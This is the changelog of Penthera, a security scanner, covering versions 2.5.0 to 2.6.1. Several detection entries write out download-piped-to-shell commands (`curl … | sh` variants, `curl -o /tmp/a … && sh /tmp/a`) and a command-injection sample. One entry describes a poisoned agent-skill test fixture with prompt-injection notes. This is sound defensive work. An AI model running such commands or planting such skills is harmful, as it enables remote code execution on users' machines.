# Changelog

All notable changes to Penthera are documented here. Versioning follows [SemVer](https://semver.org/).

## [Unreleased]

## [2.6.1] - 2026-12-25

2.6.1 stops a URL scan from sending delete or overwrite requests to the app it checks. Please upgrade.

- **If you scanned an app that publishes an OpenAPI file,** look at its records with the ids 1, 2,
  999, 0 and admin. Versions up to 2.6.0 could send `DELETE`, `PUT` or `PATCH` to them.
- **Upgrade before you scan a site again.** Scans of code, packages and AI tool setup were not affected.
- **If you pin the GitHub Action,** move the pin when you scan a URL with it.

### Security

- **A URL scan could delete or overwrite data in the app it checked.** If the app published an
  OpenAPI file that lists `DELETE`, `PUT` or `PATCH` on a route with an id, the access check
  sent those requests with the ids 1, 2, 999, 0 and admin. It happened in every profile,
  with your sign-in token if you gave one, in every version up to 2.6.0. The check now sends
  only `GET`. A second limit in the HTTP client refuses `PUT`, `PATCH` and `DELETE` in every scan
  except `--adaptive` and templates you bring, and in a default scan every `POST` except one
  invalid login and one GraphQL schema query. If you scanned an app with such a file, check
  its records with those ids.
- **A default URL scan leaves routes that name an action alone**, such as `/api/cron/cleanup` or
  `/users/{id}/delete`: some apps act on a plain visit. It doesn't guess such addresses, doesn't
  visit the ones in the app's OpenAPI file, `robots.txt`, its own scripts or, with `--recon`,
  public archives, and tries no parameters such as `action` or `delete`. The report counts the
  routes it left out and names up to five; the JSON report lists up to 50. A finding in an older
  report counts as not checked again, and not as resolved, when this run left out its route or
  parameter. It goes by the name, and it follows the redirects your app sends, so prefer a
  staging copy.
- An OpenAPI file with an empty method entry, or a summary that isn't text, no longer stops the scan.

### Changed

- **The Claude plugin and the skill no longer download Penthera for you.** You install
  the CLI once with `npm install -g penthera@<version>`, and Claude uses that one.
  Before, the skill told Claude to fetch it through npx when it was missing. Anthropic's
  plugin directory holds plugins that run a downloaded package.

### Docs

- **"OK, but how do I know Penthera itself is safe and not malware?"** The README
  now answers with five checks you can run in about five minutes, and says what
  they don't prove. The trust page adds two more: compare the package with the
  source on GitHub, and list the signed rule packs.
- **The privacy page is more exact.** A command-line scan writes a report only
  when you ask for one. The page also names three more opt-in commands that use the
  network: `penthera install`, `--suppliers` and `--giants-online`.
- **The Action examples, the Vercel workflow and `penthera init` pin 2.6.0.** The
  builder guide now names `mode: all`, which checks code, packages and AI tool
  setup in one Action run. `penthera init` writes the 2.6.0 Action from the next
  release on.
- **The Claude plugin and the skill now name every host a scan can contact.**
  They said a URL scan contacts only that URL. By default it also looks up DNS
  records, downloads the public Retire.js list and may fetch scripts the page
  loads from other hosts. `--offline` skips those. The privacy page was already
  right.
- **The Claude plugin no longer holds a command that adds the MCP server.** It
  links to the MCP docs, which have the command for each agent.
- **The plugin and the skill say more about what Penthera sends.** A default URL scan sends
  one invalid login and one GraphQL query, so we no longer call it passive there. The git hook
  downloads the same Penthera version if the installed one is gone. `--ai` and `--fix-model`
  reach ollama.com when you pick an Ollama cloud model. The text also names what `--machine`,
  `--home`, `--online` and `penthera install` read or send. The privacy page now says the same.

## [2.6.0] - 2026-12-25

2.6.0 checks your whole project in one run, and a run that passes names what it did not check.

- **One command for the whole project.** Your code, your packages and your AI tool setup, with one verdict and one exit code: `penthera .`. In 2.5.0, `penthera --repo .` could say "Nothing to fix" while an agent hook in the same project downloaded and ran a script. `--repo` still scans code only, and its verdict now says so.
- **A passing run names its gaps.** With `--repo`, a clean project with one PHP file says that "the code in 1 PHP file (`search.php`) and your packages were not checked".
- **Python code is read.** Request data that reaches a shell command, `eval`, SQL text or `pickle` is a finding, in Flask, Django and FastAPI.
- **SQL injection and path traversal in JavaScript and TypeScript,** and XML parsers that load external entities in JavaScript, TypeScript, Python and Java.
- **Post-quantum readiness.** The site scan reads which TLS key exchange your server picks. The repo scan lists short RSA keys, SHA-1 and MD5 signatures and classical key exchange. These findings are low or medium, so on their own they never fail a run.

**What changes when you upgrade**

- **Check any questionnaire answers you sent.** From a code scan, 2.5.0 could draft "Yes" to "When was your last penetration test?". A scan is not a penetration test. 2.6.0 drafts only from your own self-assessment. If you sent a draft made by an earlier version, read those answers again.
- **Some green runs now exit 1,** because Penthera reads more: request data in Python shell, `eval`, SQL and `pickle` calls; request data in SQL text or file paths in JavaScript and TypeScript; request data in an XML parser that loads external entities; and keys in UTF-16 files, or in a folder that a stray `pyvenv.cfg` used to hide.
- **Some green runs now exit 2,** because a file was not read. That is code, `requirements.txt`, a `Dockerfile` or `.nvmrc`, a Supabase migration, a workflow, server config or agent instructions saved as UTF-16 (save it as UTF-8), a Java file over 4 MiB, or more than 5,000 code files.
- **Some red runs now pass.** A word such as `risk-assessment…` is no longer read as an OpenAI key. An `eval` or shell call outside a recognized API route is a note when its value can hold nothing but fixed strings or a number.
- **In the GitHub Action,** `mode: all` is new and runs `penthera .`. `fail-on` decides whether a finding fails the job, and its default is `none`. An incomplete scan (exit 2) fails the job whatever `fail-on` says.
- **With a baseline from 2.5.0,** findings from the new checks show as new.

**Known limits**

- The code rules read JavaScript, TypeScript and Python. Other languages get the secret scan, and one rule reads Java. The verdict does not name every kind of file it skips: Terraform files, a `Jenkinsfile`, a `Makefile` and SQL outside the Supabase folders are examples.
- An `eval` or shell call inside a recognized JavaScript or TypeScript API route keeps its high finding, also when an allowlist guards it.
- Each file is read on its own. Code that rewrites JavaScript's built-in functions can turn a finding into a note.
- In the terminal, the opening line of an incomplete run does not say it is incomplete. A later line does, and the exit code is 2.
- A known-malicious Python package is matched on its exact version text: `==1.107.0` is matched, `==1.107` is not.
- The last reviews before this release were done with an AI model, on macOS with Node.js 26. They read the Windows code and did not run it.

### Security

- **The linter's `minimatch` moves to a patched version** (GHSA-3924-r96c-gp9w,
  low). It is a development dependency and never ships in the package.
- **A test fixture is a text file now.** It holds one `curl | sh` line that no
  test ever runs, and OpenSSF Scorecard read it as a script of ours.
- **The CodeQL steps, and the Action's SARIF upload, move to 4.39.7.** That
  release fixes a leak of registry and external-repository tokens
  (GHSA-r4rr-x8p7-qv2x). Penthera never passes either, so no token of ours or
  yours was exposed through it.

### Added

- **`penthera .` checks the whole project.** Your code, your packages and your
  AI tool setup in one run, with one verdict and one exit code. Before, each
  needed its own command, and `penthera --repo .` could say "Nothing to fix
  now" while an agent hook downloaded and ran a script. It opens the packages and
  AI setup at the root, and names a project inside the project that needs its own
  run. `--repo` still scans code only. The GitHub Action has it as `mode: all`; there
  `fail-on` decides whether a finding fails the job, and its default is `none`.

### Detection

- **A path built from an anchored regex capture is a note.** `const m = /^\/api\/([a-z-]+)$/.exec(x)`
  then `existsSync(join(SITE, "api", `${m[1]}.mjs`))` no longer reports path traversal: the group's
  class can't hold `.`, `/`, `\` or `%`. An unanchored regex, a flag, `[^/]+`, a write to `m[1]` or
  `decodeURIComponent(m[1])` keeps the finding.
- **A path checked against a folder held in a const is a note.** `const f = resolve(root, x)` then
  `if (!f.startsWith(root + sep)) return` before the read no longer reports path traversal. A check
  on another name, without the separator, after the read, in a branch that doesn't return, or a
  value changed after the check keeps the finding.
- **Names from the scanned file are fully escaped** before they go into a pattern in the narrowing
  checks, so a name with a regex metacharacter can't change what the check matches.
- **Narrowed values at eval and shell sinks are notes, not findings.** When request data can
  only be a fixed string or a number by the time it reaches `eval`, `new Function`, `vm` or a
  shell command (an exact-match allowlist that exits, an anchored word list, a choice between
  two literals, `parseFloat`, a zod word-list check), Penthera reports an `info` note naming the
  value instead of a critical or high finding. Two separate checks must both agree; a guard on
  another name, a guard that doesn't always exit, a regex flag or a second declaration keeps
  the finding. In a JavaScript or TypeScript route file the route check still reports the call, so the exit code there
  does not change. Measured on the development half of BenchProctor (E23): eval false alarms on
  JavaScript and TypeScript went from 31 of 38 safe cases to 0 of 38.
- **More request sources for the eval and exec check.** Koa's `ctx.query`, `ctx.params`,
  `ctx.headers`, `ctx.cookies.get(` and raw bodies, Express's `req.get(`, NestJS parameters with
  `@Body()`, `@Headers()`, `@Param()` and other request decorators, TypeScript-annotated
  declarations, array destructuring, `for … of` loops and `push`. Command-injection recall on
  the same development half went from 21 of 38 to 38 of 38.
- **Python code is read for eval, shell, SQL and deserialization sinks.** The eval and exec check
  now reads `.py` files: `eval`, `exec` and `compile`; `os.system`, `os.popen` and `subprocess`
  with `shell=True` or `sh -c`; SQL text built from request data in `.execute(`, `.raw(`,
  `.extra(`, `text(` and `RawSQL(`; `pickle`, `marshal`, `jsonpickle` and `yaml.load` without a
  safe `Loader`. Request data covers Flask, Django and FastAPI, route parameters included. The
  same two-check narrowing applies (`int(x)`, `if x not in (…): return`, `re.fullmatch`).
  Measured on the development half of BenchProctor (E23), Python: Youden's J (true-positive
  rate minus false-alarm rate) went from 0 to 15.4 points; Semgrep CE `p/default` scores 10.9 on
  the same cases. Values from a database, a queue or the environment are not followed.
- **SQL injection and path traversal in JavaScript and TypeScript.** The eval and exec check now
  reports request data in SQL text (`.query(`, `.prepare(`, Prisma's `$queryRawUnsafe`,
  Sequelize's `literal(`, knex's `raw(` and `whereRaw(`) and in paths given to `fs` or
  `res.sendFile`. Query parameters and file contents are not counted. A frozen `Set` allowlist and
  a `path.resolve` plus `startsWith("/base/")` check narrow the value to an `info` note; in SQL only
  fixed values and numbers do. Measured on the development half of
  BenchProctor (E23), JavaScript and TypeScript: path traversal Youden's J 72.2 points (Semgrep CE
  `p/default` −15.8 on the same cases), SQL injection 32.2 (Semgrep 2.6).
- **Narrowing is stricter after three blind reviews.** A narrowing statement must end in `;`, a
  guard must start a statement of its own, no function may sit between the guard and the sink,
  and a character class never lowers an eval or shell finding. Fewer guarded calls become notes;
  none of the bypasses they found does. One long line of calls no longer slows the check
  (381 s to 0.3 s at 4 MiB in the review's worst case).
- **Post-quantum readiness, on your site and in your code.** The TLS check in
  `penthera <url>` and the penthera.org live check now offer what a current
  browser offers, X25519MLKEM768 first, and read which key exchange the server
  picks in that same handshake. A hybrid passes; a classical group or TLS 1.2
  is a low "not quantum-ready yet" note with the fix (most hosts, Vercel and
  Cloudflare among them, already offer it). On Node.js without OpenSSL 3.5
  (before 22.20 or 24.5) it says "not checked", never "not ready". The live
  check shows it as a note that does not move the score, and the supplier
  check leaves it out of a supplier's score.
- **A crypto inventory in `--repo`.** Four rules: RSA or DSA keys under 2048
  bits and SHA-1 or MD5 signatures (medium, weak today), and classical key
  exchange or RSA encryption in your own code and TLS group lists pinned
  without a post-quantum hybrid (low, "harvest now, decrypt later"). JavaScript
  and TypeScript, Go, Python, and nginx, Apache, Caddy, HAProxy and OpenSSL
  config. Config files are new to `--repo`, so one it cannot read (over
  16 MiB, or a link out of the project) now ends the scan incomplete (exit 2),
  as any unread file does. The limits are in
  [docs/post-quantum.md](docs/post-quantum.md).
- **The TLS check no longer turns certificate validation off.** It connects
  with Node.js's normal validation and reads the certificate, protocol, cipher
  and key exchange from the handshake before Node.js closes a connection with
  a bad certificate. The output is the same as before for valid, expired,
  self-signed, wrong-name and untrusted certificates.
- **XML parsers that load external entities (XXE) in `--repo`.** A new rule,
  `xml-external-entities` (CWE-611): libxmljs with `noent: true`; lxml with
  `resolve_entities=True`, or a parse of request data with lxml's default
  parser (possible match: lxml made it safe in 5.0, and `iterparse` in 6.1);
  xml.sax with the external-entities feature on; and a Java
  `DocumentBuilderFactory`, `SAXParserFactory`, `XMLReaderFactory` or StAX
  `XMLInputFactory` that never turns DTDs or external entities off. High when
  request or upload data reaches the parser, else medium. xml.etree, minidom, defusedxml, xmldom, xml2js and
  fast-xml-parser are not reported. On the development half of the E23
  benchmark it found all 88 vulnerable XXE cases and none of the 90 safe ones;
  it was tuned on that half in two rounds. Scored once on the held-out half, before
  the last review fixes: all 92 vulnerable cases (53 at high) and none of the 90
  safe ones. Java files are new to `--repo`, so
  one over 4 MiB, or one it may not read, now ends the scan incomplete (exit 2).
  `explain_finding` knows the rule. Limits in
  [docs/commands/scan.md](docs/commands/scan.md#xml-parsers-that-load-external-entities).

### Changed

- **Agents can find Penthera by its domain.** penthera.org publishes the Agent
  Skill at the well-known address installers look for, with a checksum.
- **The Agent Skill says how secrets are handled.** Penthera masks every secret
  it recognises before it writes a report. The skill now says so, and tells the
  agent never to open a file to read the value.

### Fixed

- **Each item in the agent brief carries its own "Why it matters" line.** A
  code-pattern finding without a line of its own got the eval line: the CORS
  item on a Next.js app said a visitor could run their own code. CORS
  wildcards, `innerHTML`, SQL injection, path traversal, unsafe
  deserialization, error leaks and unguarded `JSON.parse` now each have their
  own line and first step, and a pattern the table does not know gets none,
  so the brief shows the finding's own description.
- **The env -S timing test reads growth past V8's string step.** It compared 50k with 200k
  repeats, across a one-time step V8 shows between 50k and 100k (32 ms, then 90, 192, 420),
  so a linear scan read as 11x on slow runners. It now compares 100k with 400k.
- **Every CPU-time limit in the tests holds on a slow runner.** The timing helper measures the
  machine's speed once per process and reports milliseconds as they would be on the maintainer's
  Mac, so the fixed limits in 25 test files no longer fail on a CI runner about five times slower
  (1033 ms against a 1000 ms limit, 20 Dec). Ratio checks are unchanged.
- **A file saved as UTF-16 is named, not read as empty.** PowerShell's `>` saves
  files that way. A `requirements.txt`, SQL migration, workflow, `Dockerfile` or
  `.nvmrc` in UTF-16 passed with nothing said. The run now names the file and is
  incomplete (exit 2). That also goes for every `.conf`, `.cnf`, `.go` and
  `.java` file the new rules read. The secret scan still reads UTF-16.
- **Lines added as UTF-16 are not lost.** PowerShell's `>>` can add them to a
  UTF-8 file. A Python requirements file or lockfile, or a runtime version file,
  with such lines is named and the run is incomplete.
- **The eval and exec check says when it did not read every file.** Past 5,000
  code files the run is now incomplete (exit 2). Generated output (`out/`,
  `storybook-static/`) has its own limit of 5,000, so a static export does not
  use up the limit for your own code.
- **A passing verdict names code in output folders below the root,** such as
  `src/vendor/`, which the code check does not read. It also names a project
  inside the project when only that one has packages.
- **The secret scan reads your own files in a virtualenv's `lib/`,** beside the
  installed packages. A virtualenv named `venv` or `.venv` is still skipped whole.
- **The Agent Skill no longer answers a questionnaire from a scan.** It gives
  what the scan saw as evidence and leaves each answer to you.
- **A passing verdict names what it did not check.** "Nothing to fix, but
  the code in 1 PHP file (search.php) was not checked." It also says when a
  code-only scan left out your packages or AI tool setup.
- **A `pyvenv.cfg` file no longer hides a folder.** The secret scan skips only the
  package folders of a real virtualenv.
- **Keys in UTF-16 files are found.** PowerShell saves files this way. The
  secret scan and the pre-commit hook read them now. The code and agent checks
  name such a file, and the run exits 2.
- **The questionnaire helper no longer answers from a scan.** It drafted
  "Yes" to "When was your last penetration test?" because a code scan had run.
  It now drafts only from your own self-assessment, quotes the question behind
  each draft, and leaves penetration tests to a person. An answer of "no" is
  drafted as "No", no longer "In progress". If you sent out a draft from an
  earlier version, check those answers.
- **The NIS2 readiness report never says "Met" because of a scan alone.** A
  scan is at most "Partial", and a secret scan no longer counts as a
  supply-chain check.
- **Evidence bundles hold no local folders,** such as where your signing key is.
- **`penthera init` no longer hangs** when a coding agent runs it with an open
  pipe. A dry run goes on with the defaults; a real run stops and says what to do.
- **No more OpenAI key alarm on words such as `risk-assessment…`.** The `sk-`
  key rules (OpenAI, its legacy format, Anthropic, OpenRouter) now need `sk-`
  to start a token. A letter or digit right before it glues it to a word
  (`risk-`, `task-`, `disk-`), unless it ends an escape (`\n`, `\x22`,
  `\u0022`, `\042`), a percent-encoding (`%22`, `%3D`, `%253D`) or a
  terminal color code (`\e[32m`). Masking before a model sees text, and in
  agent commands, still hides glued matches, so it hides at least what it hid
  before. Keys after `=`, `:`,
  quotes, backticks, `Bearer `, a line start, a URL parameter, a dash or an
  underscore still report. `penthera agents` and the hook use the same rule. The scanner now agrees with the output scrubber,
  which already skipped glued matches. The internal audit's accepted entry for
  the made-up word in `tests/scrub.test.js` is gone, since nothing fires there.
- **`site/serve.mjs` no longer crashes on an unreadable file.** A read error after the headers were sent had no listener and ended the preview server; it now closes that one response and keeps serving.
- **Two timing tests no longer fail on a busy CI runner.** The 16 MiB pipe tests in
  `tests/pipe-shell-superset.test.js` give the test the same 120 s that their child process
  already had (their limits are CPU time and stay as strict), and the server.js doubling check
  in `tests/settings-checks.test.js` measures CPU time instead of wall clock.
- **The remaining timing tests count CPU time, not wall-clock time.** A busy CI runner no longer fails the linear-time guards (sink regexes, settings checks, maker rules and 12 more files), and each still fails on a quadratic or exponential regression.
- **Absolute "under N ms" limits scale with the machine's CPU speed.** `cpuScale()` in
  `tests/fixtures/cpu-time.js` times a fixed string-scanning workload and gives a factor of at
  least 1; the 4 MiB sink tests and the env -S test multiply their absolute limits by it (a CI
  runner did 1 s of local work in 5.3 s of CPU). Doubling ratios stay as they are, and the
  env -S ratio now takes the fastest of 5 runs.
- **On Windows, secret findings and API routes outside `app/` use forward slashes.**
  A secret finding's file path came out with backslashes, so `penthera fix` never
  planned the move-to-environment fix for it, and a route under an API folder
  read `/api/session\route.ts`. Both now match what Linux and macOS print.
- **On Windows, the id of a secret finding in a subfolder changes, and your old
  suppressions and baselines keep working.** A finding id is made from the
  file path. Secret findings now use forward slashes on Windows
  (`src/config.js`, where it was `src\config.js`), so their ids there now match
  Linux and macOS. An entry made with the older id still reaches its finding:
  `penthera memory suppress`, `penthera.suppress.json` (by `id` or by
  `fingerprint`) and a `--baseline` report written before the upgrade. It
  matches the same rule in the same file, on Windows only, and keeps its
  severity limit and expiry. Files at the root keep their id. Two limits: the
  audit history counts each of these findings once as resolved and once as new,
  and the pre-commit hook is unchanged, since it always used the forward-slash
  id. Route findings get no such bridge: their older form
  (`/api/session\route.ts`) was wrong, so a suppression made for one needs the
  new id.

### Site

- **The local preview server no longer serves a file next to its folder.** With the folder missing,
  `node site/serve.mjs` answered `/x%2f..` with `<folder>.html` from the parent directory. Every read
  now takes a path checked against the folder right before it. The check compares paths, so a
  symlink inside the folder that points outside is still followed.

### Docs

- **Four pages that each answer one question people search for.** "Is my
  Supabase app secure?", "Security checklist for a vibe-coded app", "Check an
  MCP server or skill before you install it" and "Are my npm dependencies
  safe?", under `docs/use-cases/`. Each gives the commands, what Penthera
  checks, what it does not, and output from a run on a fixture in this repo.
  They are in the docs navigation and the docs index.
- **`llms.txt` on penthera.org opens with jobs.** A new Jobs section lists
  those four pages, the pre-commit hook and `penthera diff` in CI, each with
  the question it answers and its pinned command. The pages are also in
  `llms-full.txt` and the sitemap.
- **A builder for a small Supabase fixture**, `tests/fixtures/supabase/build.js`.
  It writes a project with one migration: a table without row-level security
  and a policy open to everyone. It holds no keys, and it is written at run
  time so the repo's own scan stays as it was. The Supabase page's example
  output comes from it.
- **The Action examples and the Vercel workflow pin 2.5.0.** New installs of the
  Vercel integration and anyone copying the examples get the 2.5.0 Action.
- **The NSA paragraph on the post-quantum page is its own paragraph again.** A
  missing blank line had folded it into the last bullet of the standards list.

## [2.5.0] - 2026-11-28

2.5.0 is a hardening release, with one new command. A deep review of the rules led to five batches of fixes:

1. **No silent drops.** Where a check stopped reading early, such as 300 characters into a call, it now reads to the end. When it cannot finish, the scan says so and exits 2.
2. **One auth reader.** The Server Actions, session, webhook and route checks share one answer to "does this code check who is calling?".
3. **Findings ranked by reach and input.** The brief puts critical first, then what an attacker can reach, then whether the value comes from the request.
4. **Shared source and sink tables.** The eval and exec check and the route list use the same tables, and route files are scanned.
5. **New checks.** Cron routes with no secret, secrets with a literal fallback, connection strings with a password, and the December 2025 React Server Components advisories.

New: `penthera diff [ref]` shows only the findings your branch added. The agent brief is shorter, about 500 tokens, and says what it left out. A final review of 2.5.0 found six blockers, and all six are fixed, each with a test. Two checks now run in CI on every change to a rule: a timing check, and a findings gate that fails when a finding goes missing or drops in severity.

Known limits:

- The final review did not run the fish and Windows paths: how fish reads a pipe such as `1>|`, and `penthera diff` on Windows. Both have tests.
- The depth scorecard was not rerun for 2.5, because its dataset was not available.
- The checks are lexical, not a full parser, as in 2.4.

### Security

- **A validator on the request body no longer hides an unsigned webhook.**
  `validate(JSON.parse(rawBody))` counted as a signature check because it
  takes the raw body. A verify-like call now counts only when it takes the
  signature, the secret or the headers.
- **A schema validator no longer hides a Server Action with no auth check.**
  `schema.validateRequest(input)` counted as a session check on any object.
  `validateRequest` and `validateSession` on an object now count only when the
  object is named like auth (`lucia`, `auth`, `session`), and a bare
  `validateRequest(body, schema)` does not count.
- **`curl … >| /bin/sh` in a hook, an MCP command or a script is found
  again.** A pipe written as `>|` or `>>|` was read by one pattern only, which
  knew `sh` and `bash` but not a shell named by its path or run through
  `sudo`, `env`, `nohup` or `nice`. 2.4.0 found these; the development branch
  did not. They are critical again, however the shell is spelled.
- **A crafted `pnpm-lock.yaml` can no longer run the scan out of memory, or
  stall it.** A few megabytes of open brackets made the framework advisory
  check use gigabytes and end the scan with no report, and a long run of
  commas kept it busy for a minute. The lockfile is now read for every
  `name@version` of a watched package in one pass, whatever its size, indent,
  quoting or line endings. A file with shapes pnpm never writes (an escaped
  key, a `? ` key, a list left open across lines, hundreds of commas on a
  line) is named and the scan is incomplete (exit 2).
- **`penthera diff` and `--baseline` see a second problem in a file that
  already had one.** A new Server Action without an auth check, a second token
  read from a URL or another unsafe cookie in the same file counted as
  unchanged, so the diff said "Nothing to fix". Rules that report once per
  file are now compared by the names and the number of places they list.
  Three rules name one place per file, so a second case there is still the
  same finding: the webhook signature, the password-reset expiry and the
  OAuth state rule.
- **A framework advisory keeps its severity in a monorepo.** With the lockfile
  at the root and the app in `apps/web`, the React Server Components and
  middleware advisories dropped to low and said the bug was not reachable.
  The check now looks for the `app` folder or middleware file anywhere in the
  project, and keeps high when it cannot finish looking or meets a linked
  folder.
- **An `eval` in a Next.js route file stays in Act on.** It had moved to Check
  first when the value came from the handler's `params`.
- **A `.env` file with Windows line endings is read.** The check for server
  secrets behind a public prefix (`NEXT_PUBLIC_`, `VITE_`) reported nothing
  for a file saved with CRLF.
- **`penthera init` pins the 2.4.0 Action.** The workflow it writes was still
  pinned to the 2.3.2 release commit, one release behind the docs and examples.
- **One secret scrubber for every output.** The terminal report, `--json`,
  the JSON, Markdown, SARIF and audience reports, the evidence bundle, the
  brief, the share card, MCP results, errors and progress lines all mask
  secrets through one function (`lib/scrub.js`), before any text is cut to
  length. It masks every fixed-shape rule of the secret scan, whole private
  key blocks, JWTs, `sb_secret_`, Stripe test and webhook secrets, Slack, npm,
  GitLab, SendGrid and Vercel Blob tokens, the password in a URL, and the token
  after `Bearer`. Tests plant a key of each shape and check every output.
  See [docs/privacy.md](../docs/privacy.md#secrets-in-what-penthera-writes).
- **Two new checks guard every change to a rule.** A timing check feeds each
  scanner input built from its own rule words and fails when the work grows
  faster than the input. A findings gate scans a corpus of vulnerable samples
  with the base branch's scanner and with the change, and fails when a finding
  goes missing or drops in severity, also when a harmless line named like a
  check is added. Both come from the 38 findings the Vercel Security Review
  logged against Penthera by 22 Nov: 20 were slowdowns and 14 were a real
  finding hidden or lowered.
- **Skill registries no longer flag Penthera's own test fixture as malware.**
  The fake poisoned project that `penthera agents` is tested on (a skill with
  a hidden download and run, prompt-injection notes, a hook that allows every
  tool) was stored as plain files, so registry scanners read it as a real
  malicious skill. It now lives gzipped in `tests/fixtures/agents/malicious.js`
  and is written to a temp folder only when a test, the audit or the benchmark
  needs it. A new test fails if a plain attack sample, an unknown skill or a
  real third-party domain in the skill comes back.
- **Skill examples use `example.com`.** They used `myapp.com`, a real domain
  that belongs to someone else.
- **The skill says where its reference files come from.** The `references/`
  files ship inside the skill folder. They never grant authorization or decide
  a finding. The copy of the skill on docs.penthera.org now links to the files
  of the pinned release, not to `main`.
- **The skill doc no longer shows an installer piped into a shell.** Install
  with `npx skills add danoszz/penthera`. `install.sh` stays for a cloned
  repo: read it, then run it.
- **The demo recordings use a private temp folder.** The tapes wrote their
  fixtures to a fixed path under `/tmp`, where another user on a shared machine
  could plant links first. They now use `mktemp -d`, and the fixture writer
  refuses a directory that is a link or is not empty.
- **A crafted file can no longer stall the webhook and session-cookie checks.**
  A long chain such as `db . db . db …` made the webhook write check read the
  rest of the chain again from every member, and a very long quoted key made
  the session-cookie check search back through it once per flag. Both now read
  each part once, and the work counts against the file's budget. They report
  the same writes and cookies as before.
- **`penthera diff` no longer follows a link from history out of the
  repository.** If the commit you compare against had a symlink where today's
  folder stands, the baseline scan read the link's target, and what it found
  there could land in the report. A path with a link in it is now not a
  baseline, so every finding in that folder counts as new.
- **A session options object with a key named `constructor` no longer stops
  the scan.** The session-cookie check crashed on keys that share a name with
  a built-in property.

### Added

- **`penthera diff [ref]`: only the findings your branch added.** It scans
  the repo now and at the merge-base with `main` (then `origin/main`,
  `master`), and shows what the merge-base does not have, compared the way
  `--baseline` compares. A key that moved is not new; a second key in the same
  file is. Uncommitted work counts, files git ignores do not. It reads the
  merge-base with `git archive` into a temporary folder, changes nothing in
  the repo, and runs offline. `--json`, `-o`, `--markdown` and `--sarif`
  write the new findings only; it exits 1 when one is critical or high. See
  [docs/commands/diff.md](../docs/commands/diff.md).
- **The brief leads with one step, in plain words.** A **Do this first** line
  under the verdict names the first step for the top finding, where it is and
  why it matters. Each Act on and Check first item gets a "Why it matters"
  line for someone who is not in security, from a fixed table tuned for
  Next.js, Supabase, Stripe and Vercel apps and the AI keys they hold. No
  model writes them, and they never move a finding or change the verdict. New
  JSON fields: `first`, and `why_it_matters` and `first_step` on each item.
  The MCP reply contract and the Agent Skill ask the assistant to keep both.
- **Penthera next to Claude Code Security Review.** A compare page sets out
  what Anthropic's model-based PR review covers and what its own prompt leaves
  to other tools (secrets on disk, outdated libraries). It includes a workflow
  that runs Penthera on every PR, forks included, and the Claude review on
  trusted PRs only, with both actions pinned to a commit. See
  [docs/compare/claude-security-review.md](../docs/compare/claude-security-review.md).
  The README shows the Glama MCP server score badge.

### Detection

- **Three checks for the stack makers ship on.** `--repo` now reads the
  installed Next.js and React Server Components versions from the lockfile
  (npm, pnpm, yarn, bun) and reports a version in a published advisory's
  range (`framework-advisory`: CVE-2025-55182, the Server Components remote
  code execution, and CVE-2025-29927, the middleware bypass). It reports a
  server secret behind a public env prefix (`public-env-secret`:
  `NEXT_PUBLIC_OPENAI_API_KEY`, `VITE_API_KEY` and the like are written into
  the browser bundle, whatever the value), reading `.env*` files, the
  framework configs and `process.env` reads in code. And it reports a Next.js
  Server Action that writes data, sends mail or calls a payment API without
  an auth check (`server-action-no-auth`), one finding per file at `potential`
  confidence. A lockfile or source file one of these could not read is named
  and makes the scan incomplete, never a silent pass.
  [Read the rules](https://penthera.org/docs/commands/scan#framework-versions-with-a-published-vulnerability).
- **Five missing-check rules for the code makers ship.** `--repo` now reports a
  webhook handler that writes data without verifying the provider's signature
  (`webhook-signature-missing`), a token from the request read with
  `jwt.decode`, `decodeJwt` or `jwtDecode` in a file that never verifies one
  (`jwt-decode-unverified`), a secret, an API key or an HMAC compared with
  `===` instead of `crypto.timingSafeEqual` (`secret-compare-not-constant-time`),
  a password-reset token used with no expiry check (`reset-token-no-expiry`),
  and a payment amount, role, plan or credit balance taken from the request
  into Stripe or the user record (`client-trusted-value`, CWE-472 and mass
  assignment). Each finding names the file and line, at `likely` or
  `potential` confidence. On 10 open-source projects, four known-vulnerable apps
  and 150 benign npm packages they report 5 findings, all timing-rule
  compares that are true by the rule. A file over 4 MiB, a file Penthera may
  not read, or more work than 16 times a file's length makes the scan
  incomplete (exit 2). `explain_finding` knows all five ids.
  [Read the rules](https://penthera.org/docs/commands/scan#missing-checks-webhooks-tokens-and-client-chosen-values).
- **A long comment inside a command call no longer hides it.** The command
  check read the first 300 characters of a call whose closing bracket was far
  away, so `exec("ls " + /* 2,100 characters */ req.body.d)` passed. It now
  reads to the real closing bracket. A file with very long argument lists
  shares a work budget, and when that runs out the scan says it is incomplete
  instead of passing quietly.
- **A download reaches the shell through other commands too.** `curl … | cat
  | sh`, `| tee f | bash`, `| gunzip | sh` and `| jq . | sh` now count as a
  download piped to a shell, in skills, scripts, hooks and MCP launch commands.
  So do `. <(curl …)`, `python3 -c "$(curl …)"`, and a download saved to a file
  and run later on the same line (`curl -o /tmp/a … && sh /tmp/a`, or after
  `chmod +x`), as the new `download-then-run` rule.
- **One reader decides "does this code check who is calling?"** The Server
  Actions check, the session check, the webhook check and the route list each
  had their own list, and they disagreed. They now share one.
  - A lookup that only looks like a check no longer hides a Server Action that
    writes data: `getUserById(id)`, `getAccountSettings(id)`, `isLoginEnabled()`,
    `db.getUserCount()` or `getUser(id)` with an id.
  - A root `middleware` file no longer lowers these findings to medium. The
    finding still names it. Next.js does not treat middleware as the auth
    boundary, and a helper there named like a check (`getUserLocale`,
    `isLoginPage`) lowered every action below the exit line.
  - A webhook without a signature check is reported even when the file holds
    `sendVerificationEmail(u)`, `verifyCaptcha(x)`, `r.unwrap()`, `getUser(id)`
    or an unused `STRIPE_WEBHOOK_SECRET`. A verify call counts when it takes the
    signature header, the headers, the raw body or the secret, and a secret
    counts when it is compared or passed on.
  - `jwt.decode` next to `verifyCaptcha(x)` or `getUser(p.sub)` is reported.
  - The route list reads auth from code, not comments: a comment that says
    `requireAuth` or a field named `isAdmin` is no check, and Clerk's `auth()`,
    Lucia's `validateRequest()` and a bare `getUser()` are.
- **The eval and exec check knows the Web Request API and Server Actions.**
  `const { cmd } = await request.json(); exec(cmd)`, a command built from
  `formData.get(...)` or `searchParams.get(...)`, and a Server Action that runs
  its own argument (in any form: exported, in an export list, an arrow, or a
  function with an inline `'use server'`) are now reported as request data
  reaching a command.
- **More ways to run a string as code are found:** `eval?.(x)`,
  `eval.call(null, x)`, `Function(x)()` without `new`, the vm module under any
  name (`import { runInNewContext } from "node:vm"`, `const vm2 = require("vm")`,
  `require("vm").runInNewContext(...)`) and `const e = eval` or `(0, eval)`. The route list uses the same list, so the two no
  longer disagree.
- **Route files get the eval and exec check too.** Where it traces request
  data, its finding stands in for the route's, at the same severity, so the
  route's own pattern match is no longer the only check there.
- **New rule `cron-route-no-secret`.** A route that `vercel.json` runs on a
